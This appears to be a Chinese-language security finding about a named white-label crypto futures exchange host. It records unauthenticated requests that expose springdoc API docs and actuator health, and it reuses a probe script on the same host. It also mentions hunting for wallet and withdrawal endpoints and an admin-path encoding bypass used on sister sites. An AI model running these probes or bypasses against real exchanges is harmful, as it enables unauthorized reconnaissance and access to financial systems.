# teb.linkdevnetwork.com（Tebbit 白标）futures market 微服务 springdoc + actuator/health 匿名暴露

## 1. 前置条件
- 出口可直连目标：平台本机 CONNECT 成功但 TLS 被目标 `unexpected eof`，HTTP/80 走代理 502；
  改用一台可直连的已登记作业 VPS 出口（curl 不加代理）后全部 200。
- 无需账号 / Cookie / Authorization / APIKey；仅带常规浏览器 UA。
- 路径必须带微服务前缀：`/futures/fapi/market`（dapi 侧为 `/futures/dapi/market`）。

## 2. 请求与回显

### 2.1 OpenAPI 全量文档
```
GET /futures/fapi/market/v3/api-docs HTTP/2
Host: teb.linkdevnetwork.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36
Accept: */*
```
```
HTTP 200
Content-Type: application/json
66701 bytes

{"openapi":"3.0.3",
 "servers":[{"url":"https://teb.linkdevnetwork.com:443","description":"Inferred Url"}],
 "paths": { /* 48 条 */ }}
```
paths 构成：全部 `/v1/public/*`（行情、币种、合约参数）+ `/actuator`、`/actuator/health`、`/error`。
**不含任何 `/admin/*`、钱包、提币路由。**

### 2.2 actuator/health
```
GET /futures/fapi/market/actuator/health HTTP/2
Host: teb.linkdevnetwork.com

HTTP 200
{"status":"UP","groups":["liveness","readiness"]}
```

### 2.3 dapi 双挂载（同一份文档）
```
GET /futures/dapi/market/v3/api-docs HTTP/2
Host: teb.linkdevnetwork.com

HTTP 200 / 66701 bytes / 同一份 48 paths
```

### 2.4 阴性对照
```
GET /futures/fapi/market/actuator            -> 400 空体
GET /futures/fapi/market/actuator/env        -> 400 空体
GET /futures/fapi/market/actuator/prometheus -> 400 空体
GET /futures/fapi/market/actuator/mappings   -> 400 空体
GET /zzq-not-exist-9137abc.html              -> 200 SPA HTML（证明 2.1 的 JSON 不是前端兜底）
```

## 3. 判据
| 结果 | 结论 |
|---|---|
| 200 + `application/json` + `json.loads` 成功 + `paths` 非空 | 泄露成立 |
| 200 但 body 是 HTML（含 `<div id="app">` 等 SPA 外壳） | 网关兜底，假阳性 |
| 404 | 丢掉服务前缀 / 路径错 |
| 403 或 0B | 前缀级鉴权（可换 fapi/dapi/user/trade 变体对照，通常只有 market 开文档） |
| health 200 而 env/prometheus 400 | 正常：仅 health 放行，同样算有效证据 |

## 4. 复现脚本
不重写，直接复用 KB 891 的 AEGET 探测脚本换参数：
```
bash aeget_springdoc_apidocs_actuator_health_unauth.sh https://teb.linkdevnetwork.com /futures/fapi/market
```
脚本会一并探测 `/v2/api-docs`、swagger-config、swagger-ui、其余 actuator 端点，并按关键字筛出只读接口。

## 5. 已知否定结论（省时间）
- 该构建文档里没有 admin 控制器 → 不要在这台机器上找钱包余额/提币接口；同模板的 hashex（KB 1654）是 226 paths 且带 `/admin/*`，白标各部署差异极大，必须逐台拉文档确认。
- actuator 除 health 外全部 400，不必再刷 `env/beans/heapdump/jolokia`。

## 6. 同族参考
- KB 891 `aeget-futures-springdoc-apidocs-actuator-health-unauth`：aeget.com，同一模板，48 paths / 66360B，已验证，附可复用 bash 脚本。
- KB 1654 `hashex-net-futures-market-springdoc-apidocs-admin-226-unauth`：hashex.net，同模板 226 paths，含 `%61dmin` 编码绕过打法。